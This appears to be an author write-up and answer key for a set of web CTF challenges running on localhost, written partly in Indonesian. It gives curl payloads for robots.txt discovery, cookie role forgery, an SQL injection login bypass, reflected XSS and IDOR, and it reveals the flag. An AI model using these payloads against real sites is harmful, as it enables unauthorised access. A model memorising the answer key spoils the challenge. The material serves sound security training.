# AUTHOR WRITEUP — Hidden Page

## Vulnerability
Information Disclosure / Hidden Endpoint (robots.txt)

## Why it exists
Vulnerability: robots.txt exposes Disallow: /internal-archive-2024. Why exists: developer lupa hapus archive internal. Reproduce: curl http://localhost:8001/robots.txt → buka endpoint. Payload: GET /internal-archive-2024. Flag di /app/flag.txt dibaca di startup.

## How to Reproduce (step-by-step)
1. Buka homepage 2. Cek robots.txt → Disallow: /internal-archive-2024 3. Buka /internal-archive-2024 → flag

## Example Payload
- Challenge 01: `curl http://localhost:8001/robots.txt` → `curl http://localhost:8001/internal-archive-2024`
- Challenge 02: `curl -c jar http://localhost:8001/login -d "username=guest&password=guest" && curl -b "role=admin; session=guest" http://localhost:8001/admin`
- Challenge 03: `curl -X POST http://localhost:8001/ -d "username=' OR '1'='1' --&password=x"`
- Challenge 04: `curl "http://localhost:8001/search?q=<script>alert(1)</script>"`
- Challenge 05: login lalu `curl -b "user=guest" "http://localhost:8001/profile?id=3"`

Flag: `OWL{h1dd3n_r3c0n_m4st3r_2024}` di `/app/flag.txt  (also served at /internal-archive-2024)`

## How to Verify
```bash
docker compose up -d --build
curl http://localhost:8001/
# follow expected solution above, should contain OWL{
docker compose down
```

## Security Notes
- No privileged, no / mount, no docker.sock, non-root user `ctf`.
- Vuln isolated di app layer, bukan host.

